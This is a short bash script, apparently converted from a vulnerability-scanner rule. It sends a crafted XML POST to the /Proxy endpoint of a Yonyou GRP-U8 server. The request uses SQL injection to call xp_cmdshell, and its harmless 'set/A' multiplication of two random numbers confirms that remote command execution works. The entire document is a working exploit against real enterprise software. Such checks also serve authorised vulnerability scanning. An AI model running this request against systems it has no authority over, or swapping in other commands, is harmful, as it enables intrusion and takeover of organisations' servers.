#!/bin/bash
# Converted from pocs\yonyou-grp-u8-sqli-to-rce.yml

r1=$(( $RANDOM % (9999 - 1000) + 1000 ))
r2=$(( $RANDOM % (9999 - 1000) + 1000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/Proxy" "cVer=9.8.0&dp=<?xml version=\"1.0\" encoding=\"GB2312\"?><R9PACKET version=\"1\"><DATAFORMAT>XML</DATAFORMAT><R9FUNCTION><NAME>AS_DataRequest</NAME><PARAMS><PARAM><NAME>ProviderName</NAME><DATA format=\"text\">DataSetProviderData</DATA></PARAM><PARAM><NAME>Data</NAME><DATA format=\"text\">exec xp_cmdshell 'set/A $r1*$r2'</DATA></PARAM></PARAMS></R9FUNCTION></R9PACKET>
"
